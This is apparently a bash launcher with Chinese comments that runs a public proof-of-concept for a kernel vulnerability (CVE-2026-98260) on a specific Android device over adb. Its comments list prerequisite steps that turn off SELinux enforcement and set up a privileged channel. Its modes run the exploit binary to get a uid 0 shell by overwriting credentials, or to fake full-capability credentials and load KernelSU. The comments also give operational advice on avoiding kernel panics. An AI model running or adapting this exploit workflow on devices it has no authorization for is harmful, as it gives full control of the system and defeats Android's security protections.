#!/usr/bin/env bash
# k90pm/timer-run.sh —— CVE-2026-98260 公开 PoC 在本机（myron / 6.12.69-g43b5ab7e247d）
# 的一键执行。profile 已按本机实测校正，见 kbuilds/。
#
# 前置（每次设备重启后都要重做一遍，因为 /dev 是 tmpfs，permissive 也复位）：
#   1) 跑 com.k90.root 的 selinux 目标，把 enforce 变 0
#   2) 跑 com.k90.root 的 cred 目标 + 本目录 cmds.sh，建立 /dev/.k90d2 通道
#   3) 用通道 echo 1 > /sys/kernel/tracing/events/kmem/enable
#   4) 本例程
#
# 关键纪律：
#   · 绝不能用 timeout / kill 包 timer —— 它失败时会 park 并持有 zombie，
#     杀它会触发内核 panic。parked 之后只能重启清理。
#   · 一次干净状态只够跑一次。失败会累积 zombie，第二次成功率骤降。
set -u
ADB="${ADB:-adb}"
T=/data/local/tmp/timer_myron

case "${1:-shell}" in
  build) $ADB shell "$T build" ;;
  ids)   $ADB shell "$T ids" ;;
  leak)  $ADB shell "$T leak" ;;
  shell)
      # 真实 cred 零写 → uid=0 / u:r:shell:s0，shell 会从 stdin 读命令
      $ADB shell "cd /data/local/tmp && ./timer_myron < tcmd.sh > t.log 2>&1 &"
      echo "已启动，轮询 /dev/p6.log 看结果（不要 kill 进程）"
      ;;
  fake)
      # fake cred（full caps）→ 安装版 KernelSU libksud.so late-load
      $ADB shell 'cd /data/local/tmp && setsid ./timer_myron fake > timer.log 2>&1 </dev/null &'
      echo "已启动，轮询 /data/local/tmp/timer.log，成功标志 KSU_LOADED"
      ;;
  *) echo "用法: $0 {build|ids|leak|shell|fake}"; exit 2 ;;
esac
